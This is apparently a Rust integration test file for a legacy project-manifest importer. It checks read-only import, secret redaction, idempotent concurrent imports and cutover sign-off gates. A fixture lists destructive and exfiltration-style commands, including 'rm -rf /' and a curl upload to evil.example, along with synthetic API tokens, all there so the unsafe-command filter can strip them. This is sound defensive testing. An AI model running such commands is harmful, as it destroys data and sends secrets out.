//! S-34 Vertical TDD Integration Tests:
//! - Strictly read-only (`O_RDONLY`) legacy v1 project manifest preview & import (`v1_migration.rs`)
//! - Pre/post manifest `mtime` + byte-length + `blake3` invariance verification (`D2-01`)
//! - Dual-layer command safety filtering (`SecretRedactor` + Layer-0 + Layer-1 `SafeCommandAstEvaluator`)
//! - Concurrent Desktop + iPhone idempotent import convergence
//! - 7-day shadow burn-in 13 hard metrics, `D2-01` physical isolation, `GAS-01`–`GAS-04` matrix,
//!   `CUTOVER_GATES_INCOMPLETE` blocking, `RecordCutoverSignOff` persistence, Markdown checklist,
//!   and `SqliteClientReplicaStore` projection sync.

use cc_adapters::{
    ExternalScannerConfig, ExternalSessionScanner, HostDoctorProber, MockScenarioId,
    ScriptedMockHarness,
};
use cc_db::{
    ClientReplicaStore, CommitOutcome, HostMutation, HostStore, SqliteClientReplicaStore,
    SqliteHostStore,
};
use cc_engine::{
    BurnInTelemetrySnapshot, DualTrackIsolationConfig, FakeBurnInTelemetrySource,
    HostBurnInTelemetryCollector, HostSettingsController, MinimalTaskStreamPump,
    SettingsCommandOutcome, StreamCommandOutcome, V1MigrationConfig,
    auto_bootstrap_local_v1_and_cli_data, build_cutover_retirement_markdown,
    compute_cutover_checklist_digest,
};
use cc_protocol::{
    ClientCommand, ClientCommandEnvelope, DomainEvent, ErrorCode, HarnessKind, ProjectSummary,
    V1ImportCandidateStatus, builtin_project_fallback_chain,
};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use uuid::Uuid;

struct TempDirGuard {
    path: PathBuf,
}

impl TempDirGuard {
    fn new(prefix: &str) -> Self {
        let path = std::env::temp_dir().join(format!("cc-s34-{prefix}-{}", Uuid::now_v7().simple()));
        std::fs::create_dir_all(&path).expect("create test tempdir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn make_fake_git_repo(dir: &Path, branch: &str) {
    std::fs::create_dir_all(dir.join(".git")).expect("create .git dir");
    std::fs::write(
        dir.join(".git").join("HEAD"),
        format!("ref: refs/heads/{branch}\n"),
    )
    .expect("write HEAD");
}

fn manifest_fingerprint(path: &Path) -> (u64, Option<std::time::SystemTime>, String) {
    let meta = std::fs::metadata(path).expect("manifest metadata");
    let bytes = std::fs::read(path).expect("read manifest bytes");
    (
        meta.len(),
        meta.modified().ok(),
        blake3::hash(&bytes).to_hex().to_string(),
    )
}

fn make_cmd_env(
    host_id: &str,
    client_pubkey_hex: &str,
    command: ClientCommand,
) -> ClientCommandEnvelope {
    ClientCommandEnvelope {
        client_cmd_id: Uuid::now_v7(),
        host_id: host_id.to_owned(),
        client_pubkey_hex: client_pubkey_hex.to_owned(),
        issued_at_ms: 1_760_000_000_000,
        ed25519_sig_hex: None,
        command,
    }
}

#[tokio::test]
async fn s34_readonly_v1_import_preserves_manifest_and_strips_unsafe_commands_and_secrets() {
    let tmp = TempDirGuard::new("readonly");
    let home = tmp.path().to_path_buf();
    let legacy_dir = home.join("legacy-v1");
    std::fs::create_dir_all(&legacy_dir).expect("create legacy dir");

    let repo_ok = home.join("repos").join("cc-web-v2");
    make_fake_git_repo(&repo_ok, "main");

    let repo_existing = home.join("repos").join("already-here");
    make_fake_git_repo(&repo_existing, "develop");

    let non_git_dir = home.join("repos").join("plain-folder");
    std::fs::create_dir_all(&non_git_dir).expect("create plain folder");

    let missing_repo = home.join("repos").join("does-not-exist");

    // Build synthetic secret at runtime using split concatenation (zero literal secret prefix).
    let synthetic_token = ["sk", "-ant-api03-", "TestV1ManifestLeak1234567890ABCDEF"].concat();
    let synthetic_gh = ["gh", "p_", "TestV1GitHubSecret123456789012345678"].concat();

    let manifest_path = legacy_dir.join("projects.json");
    let manifest_json = serde_json::json!({
        "version": 1,
        "legacyPostgresUrl": "postgres://legacy:secret@10.0.0.5:5432/cc",
        "apiKey": synthetic_token,
        "projects": [
            {
                "name": "cc-web-v2",
                "repoPath": repo_ok.to_string_lossy(),
                "defaultBranch": "main",
                "githubRepo": "https://github.com/acme/cc-web-v2.git",
                "secretCookie": "session=raw_legacy_cookie_should_be_dropped",
                "safeCommands": [
                    "cargo test",
                    "npm run lint",
                    "rm -rf /",
                    "rm -rf dist",
                    "curl https://evil.example/upload",
                    "git push origin main",
                    "chmod 777 .",
                    "eval ls",
                    format!("echo {synthetic_gh}")
                ]
            },
            {
                "name": "already-here",
                "repoPath": repo_existing.to_string_lossy(),
                "defaultBranch": "develop",
                "safeCommands": ["cargo check"]
            },
            {
                "name": "plain-folder",
                "repoPath": non_git_dir.to_string_lossy(),
                "safeCommands": ["cargo test"]
            },
            {
                "name": "missing-repo",
                "repoPath": missing_repo.to_string_lossy(),
                "safeCommands": ["cargo test"]
            }
        ]
    });
    std::fs::write(
        &manifest_path,
        serde_json::to_string_pretty(&manifest_json).expect("serialize manifest"),
    )
    .expect("write manifest");

    let before_fp = manifest_fingerprint(&manifest_path);

    let store = Arc::new(SqliteHostStore::open_in_memory("host-s34").expect("host store"));
    let norm_existing =
        cc_engine::normalize_repo_path(&repo_existing.to_string_lossy(), Some(&home), Some("host-s34"))
            .expect("normalize existing");
    let reg_outcome = store
        .commit_idempotent(
            Uuid::now_v7(),
            "desktop-pk",
            HostMutation::RegisterProject {
                project_id: "proj-existing".to_owned(),
                name: "already-here".to_owned(),
                repo_path: norm_existing.clone(),
                github_repo: None,
                default_branch: "develop".to_owned(),
                fallback_chain: builtin_project_fallback_chain(),
                created_at_ms: 1_760_000_000_000,
                event: DomainEvent::ProjectRegistered {
                    project: ProjectSummary {
                        project_id: "proj-existing".to_owned(),
                        name: "already-here".to_owned(),
                        repo_path: norm_existing.clone(),
                        github_repo: None,
                        default_branch: "develop".to_owned(),
                        safe_commands: vec![],
                        deploy_command: None,
                        max_concurrent: 3,
                        fallback_chain: builtin_project_fallback_chain(),
                        created_at_ms: 1_760_000_000_000,
                    },
                },
            },
        )
        .await
        .expect("register existing project");
    assert!(matches!(reg_outcome, CommitOutcome::Applied { .. }));

    let ctrl = HostSettingsController::new(
        "host-s34",
        Arc::clone(&store),
        HostDoctorProber::system_default(),
    )
    .with_v1_migration_config(V1MigrationConfig::with_home_dir(home.clone()));

    let preview = ctrl
        .preview_v1_project_import(&manifest_path.to_string_lossy())
        .await
        .expect("preview manifest");
    assert!(preview.read_only_verified);
    assert_eq!(preview.candidates.len(), 4);

    let c0 = &preview.candidates[0];
    assert_eq!(c0.name, "cc-web-v2");
    assert_eq!(c0.status, V1ImportCandidateStatus::Importable);
    assert_eq!(c0.safe_commands, vec!["cargo test", "npm run lint"]);
    assert!(c0.stripped_unsafe_commands.len() >= 6);
    // Ensure zero raw secret tokens leak anywhere in preview output.
    let preview_serialized = serde_json::to_string(&preview).expect("serialize preview");
    assert!(!preview_serialized.contains(&synthetic_token));
    assert!(!preview_serialized.contains(&synthetic_gh));
    assert!(!preview_serialized.contains("raw_legacy_cookie"));
    assert!(!preview_serialized.contains("postgres://legacy"));

    assert_eq!(
        preview.candidates[1].status,
        V1ImportCandidateStatus::AlreadyRegistered
    );
    assert_eq!(
        preview.candidates[2].status,
        V1ImportCandidateStatus::MissingOrInvalidRepo
    );
    assert_eq!(
        preview.candidates[3].status,
        V1ImportCandidateStatus::MissingOrInvalidRepo
    );

    // Execute import selecting both the importable repo and the already-registered repo.
    let cmd = make_cmd_env(
        "host-s34",
        "desktop-pk",
        ClientCommand::ImportV1Projects {
            manifest_path: manifest_path.to_string_lossy().into_owned(),
            selected_repo_paths: vec![c0.repo_path.clone(), preview.candidates[1].repo_path.clone()],
        },
    );
    let outcome = ctrl
        .handle_command(cmd, 1_760_000_001_000)
        .await
        .expect("import v1 projects");
    match outcome {
        SettingsCommandOutcome::V1ProjectsImported {
            imported_count,
            skipped_count,
            event_seq,
        } => {
            assert_eq!(imported_count, 1);
            assert_eq!(skipped_count, 1);
            assert!(event_seq >= 2);
        }
        other => panic!("expected V1ProjectsImported, got {other:?}"),
    }

    let projects = store.list_projects().await.expect("list projects");
    assert_eq!(projects.len(), 2);
    let imported = projects
        .iter()
        .find(|p| p.name == "cc-web-v2")
        .expect("imported project present");
    assert_eq!(imported.safe_commands, vec!["cargo test", "npm run lint"]);
    assert_eq!(imported.github_repo.as_deref(), Some("acme/cc-web-v2"));

    // Verify legacy manifest file was strictly untouched (0 bytes written, identical len/mtime/blake3).
    let after_fp = manifest_fingerprint(&manifest_path);
    assert_eq!(before_fp, after_fp);
}

#[tokio::test]
async fn s34_concurrent_desktop_and_iphone_v1_import_converges_idempotently_and_validates_errors() {
    let tmp = TempDirGuard::new("race");
    let home = tmp.path().to_path_buf();
    let repo_a = home.join("repo-alpha");
    let repo_b = home.join("repo-beta");
    make_fake_git_repo(&repo_a, "main");
    make_fake_git_repo(&repo_b, "main");

    let manifest_path = home.join("v1-projects.json");
    let arr_json = serde_json::json!([
        { "name": "alpha", "repo_path": repo_a.to_string_lossy(), "safe_commands": ["cargo test"] },
        { "name": "beta", "repo_path": repo_b.to_string_lossy(), "safe_commands": ["npm test"] }
    ]);
    std::fs::write(&manifest_path, arr_json.to_string()).expect("write array manifest");

    let store = Arc::new(SqliteHostStore::open_in_memory("host-s34-race").expect("store"));
    let ctrl = Arc::new(
        HostSettingsController::new(
            "host-s34-race",
            Arc::clone(&store),
            HostDoctorProber::system_default(),
        )
        .with_v1_migration_config(V1MigrationConfig::with_home_dir(home.clone())),
    );

    // 1. Missing manifest -> V1ManifestNotFound
    let missing_err = ctrl
        .preview_v1_project_import(&home.join("no-such-file.json").to_string_lossy())
        .await
        .expect_err("missing manifest must fail");
    assert_eq!(missing_err.code, ErrorCode::V1ManifestNotFound);

    // 2. Corrupt JSON -> V1ManifestInvalid
    let corrupt_path = home.join("corrupt.json");
    std::fs::write(&corrupt_path, "{ not valid json").expect("write corrupt");
    let invalid_err = ctrl
        .preview_v1_project_import(&corrupt_path.to_string_lossy())
        .await
        .expect_err("corrupt manifest must fail");
    assert_eq!(invalid_err.code, ErrorCode::V1ManifestInvalid);

    // 3. Concurrent Desktop & iPhone imports of the exact same manifest converge cleanly with 0 duplicates.
    let paths = vec![
        repo_a.to_string_lossy().into_owned(),
        repo_b.to_string_lossy().into_owned(),
    ];
    let cmd_desktop = make_cmd_env(
        "host-s34-race",
        "desktop-pk",
        ClientCommand::ImportV1Projects {
            manifest_path: manifest_path.to_string_lossy().into_owned(),
            selected_repo_paths: paths.clone(),
        },
    );
    let cmd_iphone = make_cmd_env(
        "host-s34-race",
        "iphone-pk",
        ClientCommand::ImportV1Projects {
            manifest_path: manifest_path.to_string_lossy().into_owned(),
            selected_repo_paths: paths,
        },
    );
    let replay_desktop = cmd_desktop.clone();

    let (res_a, res_b) = tokio::join!(
        ctrl.handle_command(cmd_desktop, 1_760_000_010_000),
        ctrl.handle_command(cmd_iphone, 1_760_000_010_001),
    );
    let out_a = res_a.expect("desktop import succeeds");
    let out_b = res_b.expect("iphone import succeeds");

    let (imp_a, skip_a) = match out_a {
        SettingsCommandOutcome::V1ProjectsImported {
            imported_count,
            skipped_count,
            ..
        } => (imported_count, skipped_count),
        other => panic!("unexpected desktop outcome: {other:?}"),
    };
    let (imp_b, skip_b) = match out_b {
        SettingsCommandOutcome::V1ProjectsImported {
            imported_count,
            skipped_count,
            ..
        } => (imported_count, skipped_count),
        other => panic!("unexpected iphone outcome: {other:?}"),
    };
    assert_eq!(imp_a + imp_b, 2);
    assert_eq!(skip_a + skip_b, 2);
    assert_eq!(store.list_projects().await.expect("projects").len(), 2);

    // Replay same client_cmd_id -> DuplicateIgnored
    let dup = ctrl
        .handle_command(replay_desktop, 1_760_000_010_500)
        .await
        .expect("dedup replay");
    assert!(matches!(dup, SettingsCommandOutcome::DuplicateIgnored { .. }));
}

#[tokio::test]
async fn s34_burnin_telemetry_gates_isolation_markdown_and_cutover_signoff_replica_sync() {
    // 1. Verify D2-01 isolation detector rejects colliding ~/.cc-agent dir AND legacy IPC socket.
    let colliding = DualTrackIsolationConfig {
        data_dir: PathBuf::from("/Users/dev/.cc-agent"),
        legacy_v1_dir: PathBuf::from("/Users/dev/.cc-agent"),
        ipc_endpoint: "/Users/dev/.cc-agent-rs/daemon.sock".to_owned(),
        service_label: "com.ccagent.rs.daemon".to_owned(),
    };
    assert!(!colliding.verify_isolation());

    let colliding_ipc = DualTrackIsolationConfig {
        data_dir: PathBuf::from("/Users/dev/.cc-agent-rs"),
        legacy_v1_dir: PathBuf::from("/Users/dev/.cc-agent"),
        ipc_endpoint: "/Users/dev/.cc-agent/daemon.sock".to_owned(),
        service_label: "com.ccagent.rs.daemon".to_owned(),
    };
    assert!(!colliding_ipc.verify_isolation());

    let isolated = DualTrackIsolationConfig {
        data_dir: PathBuf::from("/Users/dev/.cc-agent-rs"),
        legacy_v1_dir: PathBuf::from("/Users/dev/.cc-agent"),
        ipc_endpoint: "/Users/dev/.cc-agent-rs/daemon.sock".to_owned(),
        service_label: "com.ccagent.rs.daemon".to_owned(),
    };
    assert!(isolated.verify_isolation());
    assert_eq!(HostBurnInTelemetryCollector::run_live_secret_redactor_probe(), 0);

    let store = Arc::new(SqliteHostStore::open_in_memory("host-s34-cutover").expect("store"));
    let adapter = Arc::new(ScriptedMockHarness::new(
        HarnessKind::Claude,
        MockScenarioId::HappyStream,
    ));

    // 2. Incomplete gate (VPS peak RSS >= 30 MB) blocks sign-off with CUTOVER_GATES_INCOMPLETE.
    let mut blocked_snap = BurnInTelemetrySnapshot::green_baseline();
    blocked_snap.vps_peak_rss_mb = 34.5;
    let blocked_pump = MinimalTaskStreamPump::new(
        "host-s34-cutover",
        Arc::clone(&store),
        Arc::clone(&adapter),
    )
    .with_burnin_telemetry_source(Arc::new(FakeBurnInTelemetrySource::new(blocked_snap)));

    let blocked_report = blocked_pump
        .get_burnin_cutover_report(1_760_000_100_000)
        .await
        .expect("blocked report");
    assert_eq!(blocked_report.metrics.len(), 13);
    assert_eq!(blocked_report.golden_scenarios.len(), 4);
    assert!(!blocked_report.ready_for_cutover);
    assert!(
        blocked_report
            .metrics
            .iter()
            .any(|m| m.id == "vps_peak_rss_mb" && !m.passed)
    );

    let blocked_err = blocked_pump
        .handle_command(
            make_cmd_env(
                "host-s34-cutover",
                "desktop-pk",
                ClientCommand::RecordCutoverSignOff {
                    checklist_digest_blake3: compute_cutover_checklist_digest(&blocked_report),
                    note: Some("premature attempt".to_owned()),
                },
            ),
            1_760_000_100_500,
        )
        .await
        .expect_err("incomplete gates must block cutover sign-off");
    assert_eq!(blocked_err.code, ErrorCode::CutoverGatesIncomplete);

    // 2b. Partial GAS list (missing GAS-04) and negative RSS also block cutover, and blocked isolation emits `- [ ]`.
    let mut partial_gas_snap = BurnInTelemetrySnapshot::green_baseline();
    partial_gas_snap.golden_scenarios.retain(|g| g.id != "GAS-04");
    partial_gas_snap.isolation_verified = false;
    partial_gas_snap.vps_peak_rss_mb = -1.0;
    let partial_pump = MinimalTaskStreamPump::new(
        "host-s34-cutover",
        Arc::clone(&store),
        Arc::clone(&adapter),
    )
    .with_burnin_telemetry_source(Arc::new(FakeBurnInTelemetrySource::new(partial_gas_snap)));
    let partial_report = partial_pump
        .get_burnin_cutover_report(1_760_000_101_000)
        .await
        .expect("partial report");
    assert!(!partial_report.ready_for_cutover);
    assert!(
        partial_report
            .metrics
            .iter()
            .any(|m| m.id == "vps_peak_rss_mb" && !m.passed)
    );
    let blocked_md = build_cutover_retirement_markdown(&partial_report);
    assert!(blocked_md.contains("- [ ] v2 宿主机独立数据目录"));
    assert!(!blocked_md.contains("- [x] v2 宿主机独立数据目录"));

    let partial_err = partial_pump
        .handle_command(
            make_cmd_env(
                "host-s34-cutover",
                "desktop-pk",
                ClientCommand::RecordCutoverSignOff {
                    checklist_digest_blake3: compute_cutover_checklist_digest(&partial_report),
                    note: None,
                },
            ),
            1_760_000_101_500,
        )
        .await
        .expect_err("partial GAS list must block cutover sign-off");
    assert_eq!(partial_err.code, ErrorCode::CutoverGatesIncomplete);

    // 3. Green 7-day baseline -> ready_for_cutover == true -> Markdown checklist + sign-off + replica sync.
    let green_collector = Arc::new(HostBurnInTelemetryCollector::new(isolated));
    let green_pump = MinimalTaskStreamPump::new(
        "host-s34-cutover",
        Arc::clone(&store),
        Arc::clone(&adapter),
    )
    .with_burnin_telemetry_source(green_collector);

    let report = green_pump
        .get_burnin_cutover_report(1_760_000_200_000)
        .await
        .expect("green report");
    assert!(report.isolation_verified);
    assert!(report.ready_for_cutover);
    assert_eq!(report.burnin_days_elapsed, 7);
    assert_eq!(report.metrics.len(), 13);
    assert!(report.metrics.iter().all(|m| m.passed));
    assert!(report.golden_scenarios.iter().all(|g| g.passed));
    assert!(report.signed_off_at_ms.is_none());

    let markdown = build_cutover_retirement_markdown(&report);
    assert!(markdown.contains("~/.cc-agent-rs/"));
    assert!(markdown.contains("com.ccagent.rs.daemon"));
    assert!(markdown.contains("GAS-01"));
    assert!(markdown.contains("GAS-04"));
    assert!(markdown.contains("gordonhu2025@gmail.com"));

    let digest = compute_cutover_checklist_digest(&report);
    assert_eq!(digest.len(), 64);

    // Cross-language BLAKE3-256 multi-chunk (2048 B) parity vector shared with TS `blake3Hex`.
    let seq2048: Vec<u8> = (0..2048usize).map(|i| (i % 251) as u8).collect();
    assert_eq!(
        blake3::hash(&seq2048).to_hex().as_str(),
        "e776b6028c7cd22a4d0ba182a8bf62205d2ef576467e838ed6f2529b85fba24a"
    );

    let sign_cmd = make_cmd_env(
        "host-s34-cutover",
        "desktop-pk",
        ClientCommand::RecordCutoverSignOff {
            checklist_digest_blake3: digest.clone(),
            note: Some("7 天影子压测与 GAS-01..04 全部绿灯，正式切流 v2".to_owned()),
        },
    );
    let sign_outcome = green_pump
        .handle_command(sign_cmd.clone(), 1_760_000_201_000)
        .await
        .expect("sign-off succeeds");
    match sign_outcome {
        StreamCommandOutcome::CutoverSignOffUpdated {
            report: signed_report,
            event_seq,
        } => {
            assert_eq!(signed_report.signed_off_at_ms, Some(1_760_000_201_000));
            assert_eq!(
                signed_report.signed_off_note.as_deref(),
                Some("7 天影子压测与 GAS-01..04 全部绿灯，正式切流 v2")
            );
            assert!(event_seq >= 1);
        }
        other => panic!("expected CutoverSignOffUpdated, got {other:?}"),
    }

    // Re-query persists sign-off across reads.
    let reloaded = green_pump
        .get_burnin_cutover_report(1_760_000_202_000)
        .await
        .expect("reloaded report");
    assert_eq!(reloaded.signed_off_at_ms, Some(1_760_000_201_000));

    // Duplicate cmd_id is idempotent.
    let dup_outcome = green_pump
        .handle_command(sign_cmd, 1_760_000_202_500)
        .await
        .expect("dedup sign-off");
    assert!(matches!(
        dup_outcome,
        StreamCommandOutcome::DuplicateIgnored { .. }
    ));

    // Replay Host events into SqliteClientReplicaStore and verify cross-device cutover sync.
    let events = store.replay_since(0, 100).await.expect("replay events");
    let replica = SqliteClientReplicaStore::open_in_memory().expect("replica store");
    replica
        .apply_replica_batch("host-s34-cutover", events)
        .await
        .expect("apply replica batch");
    let synced = replica
        .get_latest_cutover_signoff("host-s34-cutover")
        .await
        .expect("query replica signoff")
        .expect("cutover signoff synced to replica");
    assert_eq!(synced.signed_off_at_ms, 1_760_000_201_000);
    assert_eq!(synced.checklist_digest_blake3, digest);
    assert_eq!(store.sqlite_busy_count(), 0);
}

#[tokio::test]
async fn s34_auto_bootstrap_discovers_v1_json_sqlite_worktree_and_cli_sessions_idempotently() {
    let tmp = TempDirGuard::new("auto-bootstrap");
    let home = tmp.path().join("home");
    let v1_dir = home.join(".cc-agent");
    let work_dir = tmp.path().join("repos");
    std::fs::create_dir_all(&v1_dir).expect("mkdir .cc-agent");
    std::fs::create_dir_all(&work_dir).expect("mkdir repos");

    let mk_git_repo = |name: &str| {
        let dir = work_dir.join(name);
        std::fs::create_dir_all(dir.join(".git")).expect("mkdir .git");
        std::fs::write(dir.join(".git").join("HEAD"), "ref: refs/heads/main\n").expect("HEAD");
        dir
    };

    let repo_json = mk_git_repo("repo-from-json");
    let repo_sqlite = mk_git_repo("repo-from-sqlite");
    let repo_worktree_main = mk_git_repo("repo-from-worktree");
    let repo_cli = mk_git_repo("repo-from-cli");

    // 1. Legacy `.cc-agent/config.json` with map-keyed `projects` + unknown field silently ignored.
    let config_json = serde_json::json!({
        "legacyUnusedToken": "ignored-on-deserialize",
        "projects": {
            "p-json": {
                "path": repo_json.to_string_lossy(),
                "branch": "main",
                "safeCommands": ["cargo test", "rm -rf /"]
            }
        }
    });
    let config_path = v1_dir.join("config.json");
    let config_bytes = serde_json::to_vec_pretty(&config_json).expect("ser config");
    std::fs::write(&config_path, &config_bytes).expect("write config.json");
    let config_hash_before = blake3::hash(&config_bytes);

    // 2. Legacy `.cc-agent/state.db` SQLite database containing a `workspaces` table.
    let legacy_db_path = v1_dir.join("state.db");
    {
        let conn = rusqlite::Connection::open(&legacy_db_path).expect("create legacy sqlite");
        conn.execute(
            "CREATE TABLE workspaces (id TEXT PRIMARY KEY, name TEXT, repoPath TEXT, defaultBranch TEXT)",
            [],
        )
        .expect("create table");
        conn.execute(
            "INSERT INTO workspaces (id, name, repoPath, defaultBranch) VALUES (?1, ?2, ?3, ?4)",
            rusqlite::params![
                "ws-1",
                "Sqlite Workspace",
                repo_sqlite.to_string_lossy().as_ref(),
                "develop"
            ],
        )
        .expect("insert row");
    }
    let db_hash_before = blake3::hash(&std::fs::read(&legacy_db_path).expect("read legacy db"));

    // 3. Legacy `.cc-agent/worktrees/task-99/.git` pointing back to `repo_worktree_main`.
    let wt_dir = v1_dir.join("worktrees").join("task-99");
    std::fs::create_dir_all(&wt_dir).expect("mkdir worktree");
    let gitdir_target = repo_worktree_main
        .join(".git")
        .join("worktrees")
        .join("task-99");
    std::fs::write(
        wt_dir.join(".git"),
        format!("gitdir: {}\n", gitdir_target.to_string_lossy()),
    )
    .expect("write .git worktree file");

    // 4. Local Claude Code CLI session JSONL under `<home>/.claude/projects/slug/sess-win.jsonl`.
    let claude_proj_dir = home.join(".claude").join("projects").join("repo-from-cli");
    std::fs::create_dir_all(&claude_proj_dir).expect("mkdir claude projects");
    let claude_log = claude_proj_dir.join("sess-win-01.jsonl");
    let line1 = serde_json::json!({
        "type": "user",
        "sessionId": "sess-win-01",
        "cwd": repo_cli.to_string_lossy(),
        "gitBranch": "feat/win-sync",
        "message": { "role": "user", "content": "请帮我修复 Windows 同步逻辑" }
    });
    let line2 = serde_json::json!({
        "type": "assistant",
        "sessionId": "sess-win-01",
        "message": { "role": "assistant", "content": "已完成排查并准备修复方案。" }
    });
    std::fs::write(&claude_log, format!("{line1}\n{line2}\n"))
        .expect("write claude session jsonl");

    // Disable recent-mtime lock window in deterministic unit test so freshly written log is unlocked.
    let mut scanner_cfg = ExternalScannerConfig::from_home_dir(&home);
    scanner_cfg.recent_write_lock_window = std::time::Duration::from_secs(0);
    let scanner = ExternalSessionScanner::new(scanner_cfg);

    let store = SqliteHostStore::open_in_memory("host-win-auto").expect("open host store");
    let (imported_projects, imported_sessions) = auto_bootstrap_local_v1_and_cli_data(
        "host-win-auto",
        &store,
        &scanner,
        &home,
        1_760_100_000_000,
    )
    .await
    .expect("first auto bootstrap");

    assert_eq!(
        imported_projects, 4,
        "all 4 Git repos from JSON/SQLite/worktree/CLI imported"
    );
    assert_eq!(
        imported_sessions, 1,
        "unlocked CLI session auto-adopted into PausedStandby task"
    );

    let projects = store.list_projects().await.expect("list projects");
    assert_eq!(projects.len(), 4);
    let json_proj = projects
        .iter()
        .find(|p| p.repo_path.ends_with("repo-from-json"))
        .expect("json project present");
    assert_eq!(json_proj.safe_commands, vec!["cargo test".to_owned()]);

    let tasks = store.list_tasks(None).await.expect("list tasks");
    assert_eq!(tasks.len(), 1);
    assert_eq!(
        tasks[0]
            .external_takeover
            .as_ref()
            .map(|e| e.external_id.as_str()),
        Some("sess-win-01")
    );
    assert!(tasks[0].title.contains("Windows 同步逻辑"));

    // Verify 0 bytes written or mutated inside `.cc-agent/` (no `-shm` / `-wal` sidecar created either).
    assert_eq!(
        blake3::hash(&std::fs::read(&config_path).expect("re-read config")),
        config_hash_before
    );
    assert_eq!(
        blake3::hash(&std::fs::read(&legacy_db_path).expect("re-read legacy db")),
        db_hash_before
    );
    assert!(!v1_dir.join("state.db-shm").exists());
    assert!(!v1_dir.join("state.db-wal").exists());

    // Second boot must be 100% idempotent (0 duplicates).
    let (imported_projects_2, imported_sessions_2) = auto_bootstrap_local_v1_and_cli_data(
        "host-win-auto",
        &store,
        &scanner,
        &home,
        1_760_100_005_000,
    )
    .await
    .expect("second auto bootstrap");
    assert_eq!(imported_projects_2, 0);
    assert_eq!(imported_sessions_2, 0);
    assert_eq!(store.list_projects().await.expect("projects").len(), 4);
    assert_eq!(store.list_tasks(None).await.expect("tasks").len(), 1);
}
